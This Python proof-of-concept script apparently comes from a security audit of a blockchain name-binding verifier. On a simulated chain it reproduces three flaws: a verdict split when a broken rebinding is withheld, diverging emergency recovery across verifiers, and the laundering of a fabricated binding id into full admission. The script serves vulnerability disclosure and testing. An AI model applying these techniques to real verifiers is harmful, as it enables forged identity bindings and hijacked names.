#!/usr/bin/env python3
"""PoC 01 (BLOCKER): Consensus Split-Brain & Invalid-Binding Laundering in D18-DEC-2 0x13 Automaton.

Demonstrates against unmodified tools/seallink_verifier.py (commit 4522c4ba):
  (A) Split-brain on IDENTICAL ChainView:
      - Verifier A receives voluntary_rebind_bindings=[broken_B2, valid_B3]
        -> sets active_binding_invalid=True at B_2 maturity (L5886)
        -> rejects B_2 -> B_3 in Phase 4 (L5985: `and not active_binding_invalid`)
        -> stays permanently at (active_id=B_2, seq=2, id/b2) and refuses ORIGIN_BINDING_INVALID.
      - Verifier B receives voluntary_rebind_bindings=[valid_B3] (broken_B2 withheld)
        -> leaves active_binding_invalid=False at B_2 maturity (L5847)
        -> clears awaiting_activation on-chain at Step-3 activation (L5893-5904)
        -> ACCEPTS B_2 -> B_3 in Phase 4 (L5985), skips prev_binding_rb checks (L4528/4538),
           resets active_binding_invalid=False (L5882), and ADMITS id/b3 at (active_id=B_3, seq=3)!
  (B) Cross-verifier 0x0c emergency recovery split-brain & permanent recovery_burned:
      - A valid 0x0c targeting B_3 (seq=4) rescues Verifier B while burning recovery_seal on Verifier A.
      - A valid 0x0c targeting B_2 (seq=3) rescues Verifier A while burning recovery_seal on Verifier B.
  (C) Arbitrary non-existent B_2 laundering:
      - Even when cand_id_b2 is 32 bytes of random garbage (no B_2 JSON ever existed, no T_offer),
        chaining B_2 -> B_3 with valid B_3 JSON produces full autonomous ADMIT for id/b3!
"""

from __future__ import annotations

import copy
import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ALL_OPTIONAL_MODULES, ChainView, Tier1Verifier, make_name_history, make_segwit_input

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def h32(label: str) -> str:
    return sl.sha256(f"poc01:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def kp(seed: str) -> dict:
    sk = sl.deterministic_privkey(f"poc01:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": pk33}
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": pol,
        "spk": sl.compile_script_policy(pol)[0].hex(),
    }


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    bt = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = kp("default-funder")
    fund_txid = h32("default-fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": bt,
        "names": {},
        "name_registrations": {},
        "txs": {
            fund_txid: {
                "block_hash": bh(tip_h - 2500),
                "block_time": bt[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def clean_ch(ch: dict) -> ChainView:
    d = {k: v for k, v in ch.items() if not k.startswith("_")}
    return ChainView(copy.deepcopy(d))


def w_input(ch: dict, prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict | None = None) -> dict:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["spk"])


def add_tx(ch: dict, txid: str, h: int, outputs: dict, *, inputs: list | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        idx = str(max([int(k) for k in outs.keys()], default=-1) + 1)
        outs[idx] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_input(ch)],
        "outputs": outs,
    }
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def add_name(ch: dict, name: str, reg: dict, owner_pol: dict, first_h: int, updates_spec: list[dict]) -> None:
    first_val = updates_spec[0].get("value", {}) if updates_spec else {}
    upd_h = updates_spec[0]["confirmed_height"] if updates_spec else first_h + 10
    upd_txid = updates_spec[0].get("txid") if updates_spec else None
    extra = updates_spec[1:] if len(updates_spec) > 1 else None
    rec = make_name_history(
        name, reg, owner_pol, first_val,
        first_height=first_h, update_height=upd_h,
        update_txid=upd_txid,
        extra_updates=extra,
    )
    if updates_spec and "opreturn_hex" in updates_spec[0]:
        rec["updates"][1]["opreturn_hex"] = updates_spec[0]["opreturn_hex"]
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    ch["name_registrations"].setdefault(name, []).append(rec)


def build_base_scenario(*, with_dual_party_recovery: bool = True, garbage_b2_id: bool = False):
    ch = make_chain(tip_h=750500)

    k_iss_o, k_iss_cred = kp("iss-owner"), kp("iss-cred")
    k_b1, k_b2, k_b3, k_rec = kp("b1-owner"), kp("b2-owner"), kp("b3-owner"), kp("rec-owner")
    k_bs, k_ss, k_disp, k_arb = kp("bseal"), kp("sseal"), kp("disposer"), kp("arbiter")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg}
    iss_role_pin = {**iss_pin, "role_policy": {"m": 1, "pks": [k_iss_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, k_iss_o["owner_pol"], 748000, [
        {"txid": h32("iss-upd"), "confirmed_height": 748100, "value": {"link": {"cred": k_iss_cred["xonly"]}}},
    ])

    bseal_tx, sseal_tx, rseal_tx = h32("bseal-tx"), h32("sseal-tx"), h32("rseal-tx")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["spk"], "value_sat": 1000}})

    rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_disp["pk33"], k_arb["pk33"])}
    rec_spk, rec_ws = sl.compile_script_policy(rec_pol)
    if with_dual_party_recovery:
        add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": rec_spk.hex(), "value_sat": 1000}})
        nr_obj = {
            "mode": "dual_party_delayed",
            "disposer_pk": k_disp["pk33"],
            "arbiter_pk": k_arb["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"txid": rseal_tx, "vout": 0, "script_policy": rec_pol},
        }
    else:
        nr_obj = {"mode": "none"}

    orig_p = {
        "type": "seallink-origin/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_class": "person",
        "issuer": iss_role_pin,
        "request_sha256": h32("req-1"),
        "subject_initial_key": k_b1["xonly"],
        "claims": {"intended_name": "id/b1", "intended_owner_policy": k_b1["owner_pol"]},
        "binding_seal": {"txid": bseal_tx, "vout": 0, "script_policy": k_bs["owner_pol"]},
        "status_seal": {"txid": sseal_tx, "vout": 0, "script_policy": k_ss["owner_pol"]},
        "name_recovery": nr_obj,
    }
    orig_env = sl.sign_envelope(orig_p, [k_iss_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": h32("b1-fu"), "vout": 0}
    b1_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/b1",
        "registration": b1_reg,
        "owner_policy": k_b1["owner_pol"],
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("bind-tx")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(ch, bind_tx, 748500, {}, inputs=[w_input(ch, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, b1_id).hex())

    # B_2: plain non-T_offer UTXO locked to k_b2["spk"]!
    # Passes on-chain 0x13 filter (tx13_b2 spends a UTXO locked to b2_spk),
    # but FAILS off-chain _validate_voluntary_rebind_tx because plain_b2_tx is NOT an OP_NAME_UPDATE on b2_reg!
    b2_reg = {"txid": h32("b2-fu"), "vout": 0}
    plain_b2_tx = h32("b2-plain-utxo-tx")
    add_tx(ch, plain_b2_tx, 748850, {"0": {"script_pubkey_hex": k_b2["spk"], "value_sat": 1000}})

    broken_b2_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "voluntary",
        "name": "id/b2",
        "registration": b2_reg,
        "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": b1_id,
        "consent_outpoint": {"txid": plain_b2_tx, "vout": 0},
        "delay_blocks": 144,
    }
    b2_id = h32("random-nonexistent-b2-id") if garbage_b2_id else sl.object_id(broken_b2_obj)

    tx13_b2 = h32("tx13-b1-to-b2")
    f13_b2 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=b2_reg["vout"], delay_blocks=144).hex()
    add_tx(ch, tx13_b2, 749000, {}, inputs=[w_input(ch), w_input(ch, plain_b2_tx, 0, key_info=k_b2)], opreturn_hex=f13_b2, version=0x7100)
    add_name(ch, "id/b1", b1_reg, k_b1["owner_pol"], 748400, [
        {"txid": h32("b1-link"), "confirmed_height": 748600, "value": {"link": {"origin": oid}}},
        {"txid": tx13_b2, "confirmed_height": 749000, "value": {}, "opreturn_hex": f13_b2},
    ])

    # B_3: VALID T_offer + VALID 0x13 (B_2 -> B_3) AFTER B_2 Step-3 activation at 749144!
    b3_reg = {"txid": h32("b3-fu"), "vout": 0}
    offer_b3_tx = h32("b3-offer-tx")
    add_tx(ch, offer_b3_tx, 749180, {"1": {"script_pubkey_hex": k_b3["spk"], "value_sat": 1000}}, version=0x7100)
    valid_b3_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": oid,
        "seq": 3,
        "binding_mode": "voluntary",
        "name": "id/b3",
        "registration": b3_reg,
        "owner_policy": k_b3["owner_pol"],
        "supersedes_binding_id": b2_id,
        "consent_outpoint": {"txid": offer_b3_tx, "vout": 1},
        "delay_blocks": 144,
    }
    b3_id = sl.object_id(valid_b3_obj)
    tx13_b3 = h32("tx13-b2-to-b3")
    f13_b3 = sl.encode_opreturn(0x13, b3_id, b2_reg_txid_hex=b3_reg["txid"], b2_reg_vout=b3_reg["vout"], delay_blocks=144).hex()
    add_tx(ch, tx13_b3, 749200, {}, inputs=[w_input(ch), w_input(ch, offer_b3_tx, 1, key_info=k_b3)], opreturn_hex=f13_b3, version=0x7100)

    add_name(ch, "id/b2", b2_reg, k_b2["owner_pol"], 748700, [
        {"txid": h32("b2-init-upd"), "confirmed_height": 748800, "value": {}},
        {"txid": h32("b2-step3-act"), "confirmed_height": 749144, "value": {"link": {"origin": oid}}},
        {"txid": tx13_b3, "confirmed_height": 749200, "value": {}, "opreturn_hex": f13_b3},
    ])
    add_name(ch, "id/b3", b3_reg, k_b3["owner_pol"], 749100, [
        {"txid": h32("b3-init-upd"), "confirmed_height": 749120, "value": {}},
        {"txid": offer_b3_tx, "confirmed_height": 749180, "value": {}},
        {"txid": h32("b3-step3-act"), "confirmed_height": 749344, "value": {"link": {"origin": oid}}},
    ])

    base_bundle = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
    }
    ctx = {
        "oid": oid,
        "iss_pin": iss_pin,
        "b2_id": b2_id,
        "b3_id": b3_id,
        "broken_b2_obj": broken_b2_obj,
        "valid_b3_obj": valid_b3_obj,
        "rseal_tx": rseal_tx,
        "rec_pol": rec_pol,
        "rec_spk": rec_spk,
        "rec_ws": rec_ws,
        "k_rec": k_rec,
    }
    return ch, base_bundle, ctx


def run_poc() -> None:
    print("=== CASE (A): Consensus Split-Brain over IDENTICAL ChainView ===")
    ch, base_bundle, ctx = build_base_scenario(with_dual_party_recovery=True, garbage_b2_id=False)
    v = Tier1Verifier(trusted_origin_issuer_pins=[ctx["iss_pin"]], enabled_modules=ALL_OPTIONAL_MODULES)

    bundle_A = {**base_bundle, "voluntary_rebind_bindings": [ctx["broken_b2_obj"], ctx["valid_b3_obj"]]}
    bundle_B = {**base_bundle, "voluntary_rebind_bindings": [ctx["valid_b3_obj"]]}  # broken_B2 withheld!

    st_A, err_A = v.verify_origin_and_status(bundle_A, clean_ch(ch))
    st_B, err_B = v.verify_origin_and_status(bundle_B, clean_ch(ch))

    print(f"Verifier A (with [broken_B2, valid_B3]): status={st_A}, err={err_A}")
    print(f"Verifier B (with [valid_B3] only):       capacity={st_B['capacity'] if st_B else None}, "
          f"active_name={st_B['binding']['name'] if st_B else None}, "
          f"active_seq={st_B['binding']['seq'] if st_B else None}, err={err_B}")
    assert st_A is None and err_A == "ORIGIN_BINDING_INVALID"
    assert err_B is None and st_B is not None and st_B["capacity"] == "autonomous"
    assert st_B["binding"]["name"] == "id/b3" and st_B["binding"]["seq"] == 3

    print("\n=== CASE (B): 0x0c Emergency Recovery Split-Brain & Permanent recovery_burned ===")
    ch_rec = copy.deepcopy(ch)
    rec_reg = {"txid": h32("rec-fu"), "vout": 0}
    add_name(ch_rec, "id/rec", rec_reg, ctx["k_rec"]["owner_pol"], 749450, [
        {"txid": h32("rec-link"), "confirmed_height": 749460, "value": {"link": {"origin": ctx["oid"]}}},
    ])
    b4_rec_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": ctx["oid"],
        "seq": 4,
        "binding_mode": "recovery",
        "name": "id/rec",
        "registration": rec_reg,
        "owner_policy": ctx["k_rec"]["owner_pol"],
        "supersedes_binding_id": ctx["b3_id"],
        "next_recovery_vout": 0,
        "next_recovery_policy": ctx["rec_pol"],
    }
    b4_rec_id = sl.object_id(b4_rec_obj)
    rec_spend_tx = h32("tx0c-for-b3")
    sig_hex = "3044" + "0220" + "11" * 32 + "0220" + "22" * 32 + "01"
    ch_rec["txs"][ctx["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_spend_tx
    add_tx(
        ch_rec, rec_spend_tx, 749500,
        {"0": {"script_pubkey_hex": ctx["rec_spk"].hex(), "value_sat": 1000}},
        inputs=[{"prev_txid": ctx["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", sig_hex, sig_hex, ctx["rec_ws"].hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, b4_rec_id).hex(),
    )

    st_rA, err_rA = v.verify_origin_and_status({**bundle_A, "recovery_bindings": [b4_rec_obj]}, clean_ch(ch_rec))
    st_rB, err_rB = v.verify_origin_and_status({**bundle_B, "recovery_bindings": [b4_rec_obj]}, clean_ch(ch_rec))
    print(f"0x0c targeting B_3 (seq=4) on Verifier A: status={st_rA}, err={err_rA} (recovery_seal BURNED on A!)")
    print(f"0x0c targeting B_3 (seq=4) on Verifier B: active_name={st_rB['binding']['name'] if st_rB else None}, "
          f"active_seq={st_rB['binding']['seq'] if st_rB else None}, recovery_burned={st_rB['recovery_burned'] if st_rB else None}, err={err_rB}")
    assert st_rA is None and err_rA == "ORIGIN_BINDING_INVALID"
    assert err_rB is None and st_rB["binding"]["name"] == "id/rec" and st_rB["binding"]["seq"] == 4 and not st_rB["recovery_burned"]

    # Conversely, 0x0c targeting B_2 (seq=3, supersedes B_2): rescues Verifier A while BURNING recovery on Verifier B!
    ch_rec2 = copy.deepcopy(ch)
    add_name(ch_rec2, "id/rec", rec_reg, ctx["k_rec"]["owner_pol"], 749450, [
        {"txid": h32("rec-link"), "confirmed_height": 749460, "value": {"link": {"origin": ctx["oid"]}}},
    ])
    b3_rec_obj = {**b4_rec_obj, "seq": 3, "supersedes_binding_id": ctx["b2_id"]}
    b3_rec_id = sl.object_id(b3_rec_obj)
    rec_spend_tx2 = h32("tx0c-for-b2")
    ch_rec2["txs"][ctx["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_spend_tx2
    add_tx(
        ch_rec2, rec_spend_tx2, 749500,
        {"0": {"script_pubkey_hex": ctx["rec_spk"].hex(), "value_sat": 1000}},
        inputs=[{"prev_txid": ctx["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", sig_hex, sig_hex, ctx["rec_ws"].hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, b3_rec_id).hex(),
    )
    st_r2A, err_r2A = v.verify_origin_and_status({**bundle_A, "recovery_bindings": [b3_rec_obj]}, clean_ch(ch_rec2))
    st_r2B, err_r2B = v.verify_origin_and_status({**bundle_B, "recovery_bindings": [b3_rec_obj]}, clean_ch(ch_rec2))
    print(f"0x0c targeting B_2 (seq=3) on Verifier A: active_name={st_r2A['binding']['name'] if st_r2A else None}, "
          f"active_seq={st_r2A['binding']['seq'] if st_r2A else None}, recovery_burned={st_r2A['recovery_burned'] if st_r2A else None}, err={err_r2A}")
    print(f"0x0c targeting B_2 (seq=3) on Verifier B: active_name={st_r2B['binding']['name'] if st_r2B else None}, "
          f"active_seq={st_r2B['binding']['seq'] if st_r2B else None}, recovery_burned={st_r2B['recovery_burned'] if st_r2B else None}, err={err_r2B}")
    assert err_r2A is None and st_r2A["binding"]["name"] == "id/rec" and st_r2A["binding"]["seq"] == 3 and not st_r2A["recovery_burned"]
    assert err_r2B is None and st_r2B["binding"]["name"] == "id/b3" and st_r2B["binding"]["seq"] == 3 and st_r2B["recovery_burned"] is True

    print("\n=== CASE (C): Laundering a Completely Fabricated/Non-Existent B_2 (random 32B cand_id) ===")
    ch_g, base_g, ctx_g = build_base_scenario(with_dual_party_recovery=False, garbage_b2_id=True)
    st_g, err_g = v.verify_origin_and_status({**base_g, "voluntary_rebind_bindings": [ctx_g["valid_b3_obj"]]}, clean_ch(ch_g))
    print(f"With garbage B_2 cand_id={ctx_g['b2_id'][:16]}... (NO B_2 JSON ever existed, NO T_offer): "
          f"capacity={st_g['capacity'] if st_g else None}, active_name={st_g['binding']['name'] if st_g else None}, seq={st_g['binding']['seq'] if st_g else None}, err={err_g}")
    assert err_g is None and st_g["capacity"] == "autonomous" and st_g["binding"]["name"] == "id/b3" and st_g["binding"]["seq"] == 3

    print("\nPOC 01 CONFIRMED: 0x13 consensus split-brain + 0x0c recovery divergence + invalid-B_2 laundering reproduced!")


if __name__ == "__main__":
    run_poc()
